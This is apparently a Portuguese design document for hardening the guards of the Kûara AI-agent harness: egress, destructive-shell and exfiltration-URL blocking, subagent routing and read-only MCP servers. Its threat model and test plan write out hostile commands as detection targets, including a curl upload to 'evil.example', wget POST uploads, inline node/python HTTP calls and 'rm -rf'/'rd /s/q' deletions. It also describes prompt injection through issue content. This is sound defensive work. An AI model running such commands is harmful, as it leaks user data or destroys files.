# Design: wave-p0-hardening

## Visão Geral

O repositório canônico do **Kûara** (`kuara`) concentra o runtime `stdlib-only` em `scripts/harness/`, o empacotador PEP 517/660 em `src/kuara/_build_backend.py`, a baseline de controles em `harness/core.toml`, o catálogo MCP somente leitura em `harness/mcp-catalog.toml` e o bundle distribuível em `plugin/`.

Este design atende integralmente os 34 critérios de aceite (`1.1`..`7.4`) definidos em `specs/wave-p0-hardening/requirements.md` sob quatro invariantes invioláveis:

1. **Runtime `stdlib-only`:** zero dependências de terceiros em `[project] dependencies = []` e `[build-system] requires = []` (Python `>= 3.11`).
2. **Paridade *fail-closed* multi-provedor:** todo bloqueio ou erro de inspeção em `PreToolUse` retorna código `0` + JSON `{"decision": "deny", "reason": ...}` para `--agent antigravity` e código `2` + `stderr` para `--agent claude`.
3. **Preservação integral:** `52` skills, `16` packs, `10` guardas e `4` hooks preservam seu comportamento legítimo sem afrouxamento de asserções ou sensores.
4. **Raiz de recuperação e baseline sob controle humano (`ADR-0001`):** `scripts/harness/cli.py` e `harness/baseline.json` (`check_tamper.py --update`) permanecem restritos a etapas humanas dedicadas (`- _Executor: humano_`).

## Arquitetura

```mermaid
flowchart LR
  HookEvent["Evento Hook (Antigravity / Claude)"] --> CliEntry["scripts/harness/cli.py (Raiz Humana + STATE_DIR POSIX)"]
  CliEntry --> HookDisp["scripts/harness/hook.py (Dispatcher + STATE_DIR POSIX)"]
  HookDisp --> GuardLayer["scripts/harness/guards.py (data_egress / dangerous_shell / exfil_url / subagent_routing)"]
  CoreToml["harness/core.toml + harness.toml"] --> ConfigMod["scripts/harness/config.py (SubagentRoutingConfig + merge)"]
  ConfigMod --> GuardLayer
  McpToml["harness/mcp-catalog.toml (14 servidores RO)"] --> McpVal["scripts/harness/mcp_catalog.py (Validacao Passiva)"]
  PyProj["pyproject.toml + LICENSE + plugin/"] --> Backend["src/kuara/_build_backend.py (PEP 639 Metadata 2.4)"]
  Backend --> DistOut["Wheel (.whl) + Sdist (.tar.gz) Deterministicos"]
```

Os subsistemas alterados se distribuem em cinco frentes desacopladas:

- **Frente 1 — Guardas `PreToolUse` (`scripts/harness/guards.py`):** endurece `data_egress` (`SEC-01`..`SEC-04`), `dangerous_shell` (`SEC-05`) e `exfil_url` (`SEC-06`), mantendo as assinaturas públicas existentes e a composição em `guards.ALL`.
- **Frente 2 — Isolamento de estado temporário (`scripts/harness/hook.py` e `scripts/harness/cli.py`, `SEC-07`):** converge `STATE_DIR` para `kuara-<uid>` em POSIX (`0o700` + validação `lstat()`) e `kuara` no Windows, com a atualização de `cli.py` isolada em tarefa humana.
- **Frente 3 — Roteamento declarativo de subagentes (`harness/core.toml`, `scripts/harness/config.py`, `scripts/harness/guards.py`, `scripts/harness/hook.py`, `SEC-08`):** declara listas de tokens/modelos em `harness/core.toml`, valida e mescla aditivamente sem enfraquecimento em `config.py` e conecta `subagent_routing(event, config_path=...)` no fluxo real de `hook.py`.
- **Frente 4 — Licenciamento MIT e empacotamento PEP 639 (`pyproject.toml`, `src/kuara/_build_backend.py`, `plugin/plugin.json`, `plugin/skills/*/SKILL.md`, `LIC-01`..`LIC-03`):** atualiza metadados para `Metadata-Version: 2.4`, empacota `LICENSE` em `<dist-info>/licenses/LICENSE` e no sdist, e adiciona metadados MIT ao plugin e às 52 skills.
- **Frente 5 — Catálogo MCP e Governança de Release (`harness/mcp-catalog.toml`, `docs/adr/0004-*.md`, `CHANGELOG.md`, manifestos `0.2.0`, `harness/baseline.json`):** corrige `spec-board-mcp` (`MCP-01`), adiciona `dbhub`, `sentry-mcp` e `linear-readonly` (`MCP-04`), sincroniza SemVer `0.2.0` e registra o ADR de controles antes do `--update` humano da baseline anti-tamper.

## Componentes e Contratos

| Componente | Interface pública (assinatura, entradas, saídas, erros) | Requisitos |
| :--- | :--- | :--- |
| `scripts/harness/guards.py` (`data_egress`, `_curl_upload`, `_is_loopback_only_target`, `_wget_upload`, `_parse_inline_node`, `_inline_http_egress`) | `data_egress(event: Event) -> str \| None`. Bloqueia `-X<METHOD>` / `--request=<METHOD>` (`POST`, `PUT`, `PATCH`, `DELETE`, case-insensitive) e prefixos longos `--data-raw=`, `--data-urlencode=`, `--data-ascii=`, `--json=`, `--form-string=` (longas case-insensitive, curtas `-d`/`-F`/`-T` case-sensitive). `_is_loopback_only_target(args, *, is_pwsh=False) -> bool` faz parsing de flags com valor e exige `>= 1` alvo e 100% dos alvos posicionais/`--url` em `http(s)://` loopback (`127.0.0.1`, `localhost`, `::1`). `_wget_upload` bloqueia `--method` (espaço ou `=`) para `POST/PUT/PATCH/DELETE`, `--body-file`, `--body-data`, `--post-file`, `--post-data` e `piped_in`. `_inline_http_egress` reaproveita `_parse_inline_python` e adiciona `_parse_inline_node` (`-e`, `--eval`, `-p`, `--print`) bloqueando clientes HTTP para destinos fora de loopback explícito. | 1.1, 1.2, 1.3, 1.4, 1.5, 1.6 |
| `scripts/harness/guards.py` (`dangerous_shell`, `exfil_url`) | `dangerous_shell(event: Event) -> str \| None` inclui `rm.exe`, chaves coladas `/s/q` ou `/q/s` (qualquer caixa) em `rd`/`rmdir`/`del`/`erase` (e `.exe`), e prefixos PowerShell válidos de `-Recurse` (`-r`..`-recurse`) + `-Force` (`-fo`..`-force`, excluindo `-f` e `-fi`..`-filter`) em `Remove-Item`/`ri`. `exfil_url(event: Event) -> str \| None` bloqueia em `event.kind == "write"` qualquer URL de `_MD_IMAGE_RE` ou `_HTML_AUTO_URL_RE` fora de loopback que contenha `?` ou `#`, além de manter `_url_payload_finding`. | 2.1, 2.2, 2.3, 2.4, 2.5, 2.6 |
| `scripts/harness/hook.py` e `scripts/harness/cli.py` (`STATE_DIR`, `default_state_dir`, `ensure_secure_state_dir`, `validate_state_dir`) | `default_state_dir() -> Path` retorna `Path(tempfile.gettempdir()) / f"kuara-{os.getuid()}"` em POSIX e `Path(tempfile.gettempdir()) / "kuara"` no Windows. `validate_state_dir(path: Path) -> None` e `ensure_secure_state_dir(path: Path) -> Path` criam com `0o700` e validam via `lstat()` (`not S_ISLNK`, `S_ISDIR`, `st_uid == os.getuid()`, `(st_mode & 0o077) == 0`), lançando `PermissionError` em qualquer violação (falha fechada em `PreToolUse`). Em `cli.py`, contrato idêntico em sintaxe compatível Python 3.6+, aplicado exclusivamente na tarefa humana. | 3.1, 3.2, 3.3, 3.4, 3.5 |
| `harness/core.toml` + `scripts/harness/config.py` (`SubagentRoutingConfig`, `merge`, `load`, `load_subagent_routing`) | `CORE_KEYS` e `TOP_LEVEL_KEYS` aceitam `"subagent_routing"`. `parse()` retorna `SubagentRoutingConfig` validado; `merge()` une aditivamente listas do projeto sobre `core.toml` e levanta `ConfigError` em chave desconhecida, tipo inválido ou colisão entre token leve do projeto e token pesado/bloqueado efetivo. `load_subagent_routing(config_path: Path \| None = None, *, root: Path = REPO_ROOT) -> SubagentRoutingConfig` resolve a configuração efetiva falhando com `ConfigError` se o arquivo alvo estiver inválido ou ausente quando `config_path` for explicitamente passado. | 4.1, 4.2, 4.3, 4.4 |
| `scripts/harness/guards.py` (`subagent_routing`) + `scripts/harness/hook.py` (`handle_pre`, `run`) | `subagent_routing(event: Event, config_path: Path \| None = None) -> str \| None` consulta `config.load_subagent_routing(config_path)`. `hook.handle_pre` passa `config_path` para `subagent_routing` (quando o callable aceita o parâmetro ou usando `config.resolve_config_path(REPO_ROOT)`). Qualquer `ConfigError` resulta em bloqueio *fail-closed* no dialeto ativo. | 4.1, 4.3, 4.4 |
| `src/kuara/_build_backend.py` + `pyproject.toml` + `plugin/plugin.json` + `plugin/skills/*/SKILL.md` | `_load_meta(root)` lê `license`, `license-files`, `authors`, `classifiers`, `urls`; `_render_metadata(meta)` emite `Metadata-Version: 2.4` com `License-Expression`, `License-File`, `Author`/`Author-email`, `Classifier`, `Project-URL`; `_dist_info_files(root, meta)` inclui `<dist-info>/licenses/LICENSE` (e `_write_metadata_dir` preserva subdiretórios); `_collect_sdist_files(root, meta)` inclui `LICENSE` na raiz; build permanece determinístico (`ZIP_DATE_TIME`, `TAR_MTIME`) e `stdlib-only`. `plugin/plugin.json` ganha `license`, `repository` e `homepage`; 52 `SKILL.md` ganham `license: MIT`. | 5.1, 5.2, 5.3, 5.4, 5.5 |
| `harness/mcp-catalog.toml` (validado por `scripts/harness/mcp_catalog.py` sem editar este módulo) | Corrige `spec-board-mcp` (`maintainer = "kuara"`, URL e paths `kuara`) e adiciona `dbhub` (`@bytebase/dbhub@2.9.0`), `sentry-mcp` (`@sentry/mcp-server@4.9.0`) e `linear-readonly` (`https://mcp.linear.app/mcp/readonly`), totalizando 14 servidores (`13` first-party + `context7`), 100% RO, passivos e validados por `mcp_catalog.validate_mcp_catalog`. | 6.1, 6.2, 6.3, 6.4 |
| Governança de release (`CHANGELOG.md`, `README.md`, `src/kuara/__init__.py`, `scripts/harness/doctor.py`, `docs/adr/0004-*.md`, `harness/baseline.json`) | Sincronização de versão `0.2.0` nos manifestos e testes (`test_version_sync.py` desacoplado do `"0.1.0"` histórico de `ADR-0001`), ADR `0004` documentando os controles alterados e atualização humana da baseline SHA-256 (`check_tamper.py --update`). | 7.1, 7.2, 7.3, 7.4 |

## Modelo de Dados

### 1. Seção `[subagent_routing]` em `harness/core.toml` e `SubagentRoutingConfig` (`scripts/harness/config.py`)

```toml
[subagent_routing]
heavy_model_tokens = ["fable", "opus", "pro"]
heavy_swarm_tokens = ["opus", "pro", "fable", "carbon", "orchestrator", "argon", "xhigh", "extra"]
light_claude_tokens = ["haiku", "sonnet"]
light_antigravity_models = ["flash", "flash_lite", "flash-lite"]
light_antigravity_tokens = ["flash", "helium"]
light_swarm_unconditional_tokens = ["helium", "flash", "hydrogen", "haiku"]
light_swarm_tiered_tokens = ["neon", "sonnet"]
light_swarm_allowed_tiers = ["low", "medium"]
```

```python
@dataclass(frozen=True, slots=True)
class SubagentRoutingConfig:
    heavy_model_tokens: tuple[str, ...] = ("fable", "opus", "pro")
    heavy_swarm_tokens: tuple[str, ...] = (
        "opus",
        "pro",
        "fable",
        "carbon",
        "orchestrator",
        "argon",
        "xhigh",
        "extra",
    )
    light_claude_tokens: tuple[str, ...] = ("haiku", "sonnet")
    light_antigravity_models: tuple[str, ...] = ("flash", "flash_lite", "flash-lite")
    light_antigravity_tokens: tuple[str, ...] = ("flash", "helium")
    light_swarm_unconditional_tokens: tuple[str, ...] = ("helium", "flash", "hydrogen", "haiku")
    light_swarm_tiered_tokens: tuple[str, ...] = ("neon", "sonnet")
    light_swarm_allowed_tiers: tuple[str, ...] = ("low", "medium")
```

- **Validação de tokens:** cada lista em `[subagent_routing]` aceita somente strings não vazias correspondendo a `^[a-z0-9][a-z0-9._-]*$` (comparadas após `.strip().lower()`), deduplicadas em ordem.
- **Invariante de não-enfraquecimento na mesclagem (`config.merge`):**
  - Se `core.toml` omitir `[subagent_routing]` (compatibilidade com fixtures mínimas de testes antigos), aplicam-se os defaults de `SubagentRoutingConfig`.
  - Se `harness.toml` / `.harness/config.toml` declarar `[subagent_routing]`, cada campo declarado é mesclado via união `_union(core_field, project_field)` — um projeto nunca pode esvaziar nem remover tokens do `core.toml`.
  - Conflitos proibidos (levantam `ConfigError`):
    - Qualquer token leve (ou subtoken de `light_antigravity_models`) igual a `"inherit"` ou presente em `merged.heavy_model_tokens`;
    - Qualquer token em `light_antigravity_models` (tokenizado), `light_antigravity_tokens`, `light_swarm_unconditional_tokens`, `light_swarm_tiered_tokens` ou `light_swarm_allowed_tiers` presente em `merged.heavy_swarm_tokens`.

### 2. Regras de parsing para `SEC-01`..`SEC-06` (`scripts/harness/guards.py`)

- **`SEC-01` (`_curl_upload`):**
  - `_CURL_UPLOAD_SHORT_PREFIXES = ("-d", "-F", "-T")` (case-sensitive).
  - `_CURL_UPLOAD_LONG_PREFIXES = ("--data=", "--data-raw=", "--data-binary=", "--data-urlencode=", "--data-ascii=", "--json=", "--form=", "--form-string=", "--upload-file=")` (comparado sobre `tok.lower()`).
  - `_CURL_WRITE_METHODS = frozenset({"POST", "PUT", "PATCH", "DELETE"})`.
  - Extração de método: `-X <M>`, `--request <M>` (case-insensitive na flag longa), `-X<M>` colado (`tok.startswith("-X") and len(tok) > 2`), `--request=<M>` (`tok.lower().startswith("--request=")`).
- **`SEC-02` (`_is_loopback_only_target`):**
  - Conjunto explícito `_CURL_VALUE_FLAGS` de flags `curl` que consomem o próximo token como argumento (ex.: `-H`, `--header`, `-o`, `--output`, `-u`, `--user`, `-A`, `--user-agent`, `-e`, `--referer`, `-b`, `--cookie`, `-c`, `--cookie-jar`, `-w`, `--write-out`, `-d`, `--data`, `--data-raw`, `--data-binary`, `--data-urlencode`, `--data-ascii`, `--json`, `-F`, `--form`, `--form-string`, `-T`, `--upload-file`, `-X`, `--request`, `--connect-timeout`, `-m`, `--max-time`, `-K`, `--config`, `--cacert`, `--cert`, `--key`, `-x`, `--proxy`, `--resolve`, `--connect-to`, `--interface`, `--retry`, `--retry-delay`, `--max-redirs`, `-D`, `--dump-header`, `-E`, `--oauth2-bearer`).
  - `--url <VAL>` e `--url=<VAL>` adicionam `<VAL>` diretamente à lista `targets`.
  - Todos os tokens posicionais (e tudo após `--`) entram em `targets`.
  - Para `is_pwsh=True`: coleta valores de `-Uri` (e prefixos PowerShell válidos `-u`/`-ur`/`-uri` quando `prefixes=True`), ignora valores de outros parâmetros PowerShell conhecidos (`-Method`, `-Body`, `-InFile`, `-OutFile`, `-Headers`, `-ContentType`, `-TimeoutSec`, `-UserAgent`, `-Form`), e coleta qualquer argumento posicional restante como `target`.
  - Cada `target` em `targets` deve ser uma URL `http://` ou `https://` válida cujo `urlparse(target).hostname` pertence a `("127.0.0.1", "localhost", "::1")`; além disso, `targets` deve ser não vazio e nenhum outro token pode conter URL externa (`_ANY_HTTP_URL_RE`).
- **`SEC-03` (`_wget_upload`):**
  - Bloqueia `seg.piped_in`, `--post-file`, `--post-data`, `--body-file`, `--body-data` (com `=` ou espaço, case-insensitive) e `--method` (com `=` ou espaço, case-insensitive) para `POST`, `PUT`, `PATCH` e `DELETE`.
- **`SEC-04` (`_parse_inline_node` e `_inline_http_egress`):**
  - `_parse_inline_node(verb, args)`: reconhece `node` / `node.exe` com `-e`, `--eval`, `-p`, `--print` (espaço ou colado/`=`), ignorando flags de valor do Node (`-r`, `--require`, `--import`, `--loader`, `--conditions`, `-C`, `--env-file`) e parando no primeiro arquivo de script ou `--`.
  - `_INLINE_PYTHON_HTTP_RE`: detecta importação ou acesso a `urllib.request`, `http.client`, `requests` ou `httpx` (incluindo `import ...`, `from ... import`, `mod.attr` e `__import__('...')`), evitando disparo em literais de texto simples como `print("requests")`.
  - `_INLINE_NODE_HTTP_RE`: detecta chamada `fetch(`, `http.request(`, `https.request(`, `http.get(`, `https.get(` e importação `require('http'|'https'|'node:http'|'node:https')` ou `from 'http'|'https'|'node:http'|'node:https'`, evitando disparo em `console.log("fetch")`.
  - Exceção loopback em `_inline_http_egress`: libera somente quando o código inline + `extra_args` contém ao menos uma URL `http(s)://` explícita, todas as URLs extraídas são loopback explícito (`127.0.0.1`, `localhost`, `::1`), não há esquemas não-HTTP (`ftp://`, `ws://`, `wss://`) e eventuais hosts literais passados a `HTTPConnection`/`HTTPSConnection` ou `hostname`/`host` também são exclusivamente loopback.
- **`SEC-05` (`dangerous_shell`):**
  - `verb in ("rm", "rm.exe")`: reutiliza `_rm_rf_targets_all_safe(args)`.
  - `verb in ("rd", "rd.exe", "rmdir", "rmdir.exe", "del", "del.exe", "erase", "erase.exe")`: expande tokens iniciados por `/` dividindo por `/` (ex.: `/s/q` -> `{"/s", "/q"}`) e bloqueia quando `"/s"` e `"/q"` estiverem presentes.
  - `verb in ("remove-item", "ri")`: normaliza `name = tok.lower().split(":", 1)[0]` (ignorando sufixo explícito `:$false`/`false`); `has_rec` casa `name.startswith("-r") and "-recurse".startswith(name)`; `has_force` casa `len(name) >= 3 and "-force".startswith(name)` (`-fo`, `-for`, `-forc`, `-force`, preservando `-f` e `-fi`..`-filter`).
- **`SEC-06` (`exfil_url`):**
  - `_is_loopback_url(url: str) -> bool`: `parsed.scheme in ("http", "https") and parsed.hostname in ("127.0.0.1", "localhost", "::1")`.
  - Em `event.kind == "write"`, para cada URL em `_MD_IMAGE_RE` e `_HTML_AUTO_URL_RE`: aplica `_url_payload_finding(url)` e, se `not _is_loopback_url(url)` e `("?" in url or "#" in url)`, bloqueia. Em `event.kind == "shell"`, mantém exclusivamente `_url_payload_finding(url)`.

### 3. Metadados PEP 639 (`ProjectMeta` em `src/kuara/_build_backend.py`)

```python
@dataclass(frozen=True, slots=True)
class ProjectMeta:
    name: str
    dist_name: str
    version: str
    description: str
    requires_python: str
    license_expression: str
    license_files: tuple[str, ...]
    authors: tuple[tuple[str, str], ...]
    urls: tuple[tuple[str, str], ...]
    classifiers: tuple[str, ...]
    scripts: tuple[tuple[str, str], ...]
```

- Cabeçalho `METADATA` / `PKG-INFO`: `Metadata-Version: 2.4`, `Name`, `Version`, `Summary`, `Author` / `Author-email`, `License-Expression: MIT`, `License-File: LICENSE`, `Classifier` (sem `License :: ...`, conforme PEP 639), `Project-URL` (`Homepage`, `Issues`, `Repository`), `Requires-Python: >=3.11`.
- Wheel: inclui `<dist-info>/licenses/LICENSE` com os bytes de `LICENSE`, listado em `<dist-info>/RECORD` com digest `sha256=<b64nopad>` e tamanho em bytes; `prepare_metadata_for_build_wheel` e `prepare_metadata_for_build_editable` gravam a subpasta `licenses/LICENSE` preservando o caminho relativo dentro de `dist-info`.
- Sdist: inclui `<prefix>/LICENSE` na raiz do tarball determinístico (`TAR_MTIME`, `uid=0`, `gid=0`).

### 4. Novas entradas do catálogo MCP (`harness/mcp-catalog.toml`, `schema_version = 1`)

| ID | Transporte | Artefato / Endpoint | Mecanismo RO (`required_ro_markers`) | Trifecta (`priv`, `untrusted`, `egress`) |
| :--- | :--- | :--- | :--- | :--- |
| `spec-board-mcp` (corrigido `MCP-01`) | `stdio` | `packages/spec-board-mcp@0.1.0` | `validate_spec.py --json` RO (`[]`) | `true`, `false`, `false` |
| `dbhub` (novo `MCP-04`) | `stdio` | `@bytebase/dbhub@2.9.0` | `--config .harness/dbhub.readonly.toml` (`["--config", "dbhub.readonly.toml"]`) | `true`, `false`, `false` |
| `sentry-mcp` (novo `MCP-04`) | `stdio` | `@sentry/mcp-server@4.9.0` | `--skills=inspect` + scopes RO (`["--skills=inspect"]`) | `true`, `true`, `false` |
| `linear-readonly` (novo `MCP-04`) | `streamable-http` | `https://mcp.linear.app/mcp/readonly` | Endpoint `/mcp/readonly` + scope `read` (`["/mcp/readonly"]`) | `true`, `true`, `false` |

## Tratamento de Erros

| Modo de falha | Sinalização | Comportamento do sistema |
| :--- | :--- | :--- |
| Bloqueio em `data_egress`, `dangerous_shell`, `exfil_url` ou `subagent_routing` | Antigravity: `exit 0` + `{"decision": "deny", "reason": "BLOCKED by harness (<guard>): ..."}`; Claude: `exit 2` + motivo em `stderr` | Impede a execução da ferramenta; nunca exibe valores de segredos ou payloads completos. |
| `STATE_DIR` adulterado em POSIX (symlink, não-dir, `st_uid != os.getuid()`, `(st_mode & 0o077) != 0`) | `PermissionError` com caminho e condição violada (sem dados sensíveis) | Em `PreToolUse` (`hook.run` / `cli.run_hook`), capturado em modo *fail-closed* (`deny` / `exit 2`); em `Stop`/`PostToolUse`/`SessionStart`, recusa ler/gravar o diretório e sinaliza erro explícito sem usar o caminho adulterado. |
| `[subagent_routing]` inválido ou conflitante em `core.toml` / `harness.toml` | `ConfigError` com campo e motivo exato | `config.load()` rejeita o carregamento; `PreToolUse` em `subagent_routing` falha fechado (`deny` / `exit 2`); `doctor.py` e `verify.py` reportam `FAIL`. |
| `LICENSE` ausente ou symlink em `_build_backend.py` | `ValueError` em `_ensure_safe_file` | Interrompe o build de wheel/sdist antes de gravar artefato incompleto ou inseguro. |
| Entrada inválida em `harness/mcp-catalog.toml` | Lista de erros em `mcp_catalog.validate_mcp_catalog` / `McpCatalogError` | Gate `structure` (`check_structure.py`) falha com `exit 1` indicando servidor e regra violada. |

## Decisões

Toda decisão tomada com o usuário entra aqui na hora, com data. Decisão revista não é apagada: marque-a como substituída e aponte a nova.

| ID | Decisão (uma frase) | Data | Motivo e quem decidiu | Alternativa descartada e motivo |
| :--- | :--- | :--- | :--- | :--- |
| D1 | Adotar bump SemVer sincronizado `0.1.0 -> 0.2.0` nos manifestos e testes do Kûara, desacoplando a asserção histórica `"0.1.0"` do `ADR-0001` e preservando `packages/spec-board-mcp/package.json` em `0.1.0`. | 2026-12-29 | `SEC-08` e `MCP-04` introduzem novas capacidades retrocompatíveis (`feat:`) segundo SemVer 2.0.0; aprovado pelo usuário no Gate 1. | `0.1.1` (patch) - descartada porque o release inclui novas capacidades declarativas (`[subagent_routing]` e 3 novos servidores MCP), não apenas correções. |
| D2 | Adicionar o trio `dbhub` (`@bytebase/dbhub@2.9.0` com `--config .harness/dbhub.readonly.toml`), `sentry-mcp` (`@sentry/mcp-server@4.9.0` com `--skills=inspect`) e `linear-readonly` (`https://mcp.linear.app/mcp/readonly`) em `harness/mcp-catalog.toml` sem alterar `scripts/harness/mcp_catalog.py`. | 2026-12-29 | Contratos oficiais verificados (DBHub v2.9.0 removeu `--readonly`; Sentry expõe `--skills=inspect`; Linear expõe `/mcp/readonly`) e `_audit_server_mcp02` já valida `required_ro_markers` genericamente; aprovado pelo usuário no Gate 1. | `atlassian` no lugar de `linear-readonly` e uso de `--readonly` no DBHub - descartadas pela escolha do usuário (`linear-readonly`) e porque DBHub 2.9.0 falha se `--readonly` for passado na CLI. |
| D3 | Resolver `STATE_DIR` para `Path(tempfile.gettempdir()) / f"kuara-{os.getuid()}"` em POSIX (`0o700` + validação `lstat()` sem symlink, `st_uid == os.getuid()` e `(st_mode & 0o077) == 0`) e `Path(tempfile.gettempdir()) / "kuara"` no Windows, isolando a atualização de `scripts/harness/cli.py` em tarefa humana. | 2026-12-29 | Elimina risco de pré-criação/symlink em `/tmp` compartilhado em POSIX, alinha marca `kuara` (nenhum teste hardcoda `"ai-harness"`) e respeita `ADR-0001`; aprovado pelo usuário no Gate 1. | Manter nome `"ai-harness"` ou chamar `chmod` em diretório pré-existente com bits `0o077` - descartadas porque mascaram possível adulteração prévia e contrariam Req 3.2/3.3. |
| D4 | Implementar mesclagem aditiva segura para `[subagent_routing]` entre `harness/core.toml` e `harness.toml`/`.harness/config.toml` em `scripts/harness/config.py`, conectando `subagent_routing(event, config_path=...)` em `guards.py` e `hook.py`. | 2026-12-29 | Permite projetos adicionarem modelos novos sem editar Python nem enfraquecer a baseline de bloqueio do `core.toml`; aprovado pelo usuário no Gate 1. | `[subagent_routing]` exclusivo de `core.toml` sem extensão por projeto - descartada para permitir extensão aditiva controlada em projetos consumidores. |
| D5 | Bloquear em `exfil_url` (`SEC-06`) qualquer imagem Markdown remota ou embed HTML auto-carregável fora de loopback com `?` ou `#` sem criar nova chave de allowlist em `harness.toml`, e usar parser de flags com valor em `SEC-02` e padrões de import/chamada em `SEC-04`. | 2026-12-29 | Caminho mais simples e seguro contra EchoLeak sem ampliar superfície de configuração; minimiza falsos positivos em flags `curl` e literais `print("fetch")`; aprovado pelo usuário no Gate 1. | Criar `[exfil_url] allow_hosts` em `harness.toml` - descartada por simplicidade (YAGNI nesta onda P0). |
| D6 | Emitir `Metadata-Version: 2.4` (PEP 639) em `src/kuara/_build_backend.py` com `License-Expression: MIT`, `License-File: LICENSE`, `<dist-info>/licenses/LICENSE` no wheel/RECORD e `LICENSE` na raiz do sdist, omitindo classifiers `License :: ...` depreciados pelo PEP 639. | 2026-12-29 | Conformidade estrita com PEP 639 / PyPA Core Metadata 2.4 mantendo backend 100% determinístico e `stdlib-only`; aprovado pelo usuário no Gate 1. | Manter `Metadata-Version: 2.1` com `License :: OSI Approved :: MIT License` - descartada por não cumprir `LIC-01` (PEP 639). |

## Segurança

Modelo de ameaças desta mudança (OWASP LLM, ASI e MCP, mais riscos clássicos de controle de acesso e sistema de arquivos).

| Ameaça (ID OWASP) | Vetor nesta mudança | Controle | Gate ou teste que verifica |
| :--- | :--- | :--- | :--- |
| LLM01 / ASI01 injeção de prompt indireta e desvio de objetivo | Conteúdo externo em issues (Linear/Sentry) ou arquivos de repo tentando induzir exfiltração ou deleção | `read_only_enforced = true` + `trifecta` explícito (`external_egress_or_write = false`) no catálogo MCP; guardas `data_egress`, `dangerous_shell` e `exfil_url` em modo *fail-closed* | `check_untrusted.py`, `test_guards.py`, `test_mcp_catalog.py` |
| LLM02 / EchoLeak divulgação de informação sensível e exfiltração zero-click | Envio de dados via `curl -XPOST`, `--json=`, `--data-raw=`, multi-alvo `curl 127.0.0.1 evil.example`, `wget --method POST`/`--body-file`, `python -c`/`node -e` HTTP, ou embeds remotos com `?`/`#` | Hardening `SEC-01`..`SEC-04` em `data_egress` e `SEC-06` em `exfil_url`, bloqueando alvos fora de loopback explícito e embeds remotos com `?`/`#` em ambos os dialetos | `test_guards.py` (novos casos `SEC-01`..`SEC-04`, `SEC-06`), `test_hook.py` (paridade Antigravity + Claude) |
| LLM05 saída do modelo como entrada não confiável | Comandos destrutivos Windows/PowerShell (`rm.exe`, `rd /s/q`, `Remove-Item -rec -for`) e valores de `[subagent_routing]` malformados | Hardening `SEC-05` em `dangerous_shell`; validação estrita por regex e detecção de conflito em `config.py` com falha fechada em `subagent_routing` | `test_guards.py` (`SEC-05`), `test_config.py`, `test_subagent_routing.py`, `check_code_risks.py` |
| LLM10 consumo ilimitado (denial-of-wallet) | Enfraquecimento de `[subagent_routing]` via `harness.toml` para liberar modelos pesados (`opus`, `pro`, `xhigh`, `extra`) em subagentes ou swarm | Mesclagem exclusivamente aditiva em `config.merge()` + rejeição com `ConfigError` se qualquer token leve colidir com a baseline pesada/bloqueada | `test_config.py`, `test_subagent_routing.py` |
| ASI02 / ASI03 agência excessiva, abuso de privilégio e integridade do harness | Ataque de symlink/pré-criação em `/tmp` contra `STATE_DIR` em POSIX (`SEC-07`); edição não autorizada de `cli.py` ou `baseline.json`; symlink traversal no `_build_backend.py` | Isolamento por `os.getuid()` + `0o700` + `lstat()` (`SEC-07`); tarefas humanas dedicadas (`- _Executor: humano_`) para `cli.py` e `check_tamper.py --update`; `_ensure_safe_file` rejeitando symlinks para `LICENSE`; ADR `0004` | `test_hook.py` (`SEC-07`), `test_integrity.py`, `test_packaging_cli.py`, `check_tamper.py`, `check_controls.py` |
| MCP01 / MCP03 / MCP09 / MCP10 segredos, ferramentas não aprovadas e context over-sharing | Novos servidores MCP (`dbhub`, `sentry-mcp`, `linear-readonly`) e links legados em `spec-board-mcp` | Pinagem exata (`@2.9.0`, `@4.9.0`), endpoint RO (`/mcp/readonly`), `required_ro_markers`, `context_loading_policy = "deferred"`, zero `@latest`/`npx -y`/`http://`/segredos e proibição absoluta de escrita em `mcp_config.json` | `check_structure.py`, `check_secrets.py`, `test_mcp_catalog.py` |

Considerado e não coberto: `LLM08` (RAG vetorial e ACL de índices) - fora de escopo porque a Onda P0 não introduz nem modifica pipelines RAG, embeddings ou bancos vetoriais; `LLM03` (pesos de modelos/datasets) - fora de escopo porque o Kûara não hospeda nem treina pesos de modelos, limitando-se a rotear identificadores de modelo configurados pelo provedor.

## Estratégia de Testes

Todos os testes abaixo são determinísticos, offline, executados em `tmp_path` com fakes/monkeypatch (sem rede real, sem relógio real, sem `sleep` e sem `skip`).

| Critério de Aceite | Tipo de teste | Teste planejado | Observações |
| :--- | :--- | :--- | :--- |
| 1.1 | Unitário | `tests/harness/test_guards.py::test_sec01_curl_attached_method_and_delete_blocked` | Cobre `-XPOST`, `-Xdelete`, `--request=PATCH`, `--request=DELETE`, `-X DELETE` fora de loopback e preservação em loopback. |
| 1.2 | Unitário | `tests/harness/test_guards.py::test_sec01_curl_long_upload_prefixes_blocked` | Cobre `--data-raw=`, `--data-urlencode=`, `--data-ascii=`, `--json=`, `--form-string=` (incluindo maiúsculas) e preservação de `-D`. |
| 1.3 | Unitário | `tests/harness/test_guards.py::test_sec02_loopback_only_target_rejects_mixed_and_non_http` | Cobre `curl -d x http://127.0.0.1:8000 evil.example`, `ftp://127.0.0.1/f`, `--url` externo e preservação de `curl -d x -H "Accept: application/json" http://127.0.0.1:8000`. |
| 1.4 | Unitário | `tests/harness/test_guards.py::test_sec03_wget_method_and_body_flags_blocked` | Cobre `--method POST`, `--method=PATCH`, `--method=DELETE`, `--body-file`, `--body-data` (`=` e espaço) e preservação de `wget https://example.test/a.tgz`. |
| 1.5 | Unitário | `tests/harness/test_guards.py::test_sec04_inline_python_and_node_http_egress` | Cobre `python -c` (`urllib.request`, `http.client`, `requests`, `httpx`) e `node -e`/`--eval`/`-p`/`--print` (`fetch`, `http.request`, `https.request`) externo vs loopback e `print("fetch")` permitido. |
| 1.6 | Integração unitária | `tests/harness/test_hook.py::test_sec01_to_sec04_dual_dialect_fail_closed` | Verifica `exit 0` JSON `deny` (`antigravity`) e `exit 2` `stderr` (`claude`) para `SEC-01`..`SEC-04`. |
| 2.1 | Unitário | `tests/harness/test_guards.py::test_sec05_rm_exe_recursive_force_blocked` | Cobre `rm.exe -rf build` bloqueado e `rm.exe -rf .pytest_cache` preservado. |
| 2.2 | Unitário | `tests/harness/test_guards.py::test_sec05_cmd_attached_sq_switches_blocked` | Cobre `rd /s/q build`, `rmdir /q/s build`, `del /S/Q build`, `erase /q/s build` e variantes `.exe`. |
| 2.3 | Unitário | `tests/harness/test_guards.py::test_sec05_remove_item_pwsh_abbreviations` | Cobre `-rec -for`, `-recurs -forc`, `-r -fo` bloqueados e `-Recurse -Filter *.tmp` / `-r -f *.tmp` permitidos. |
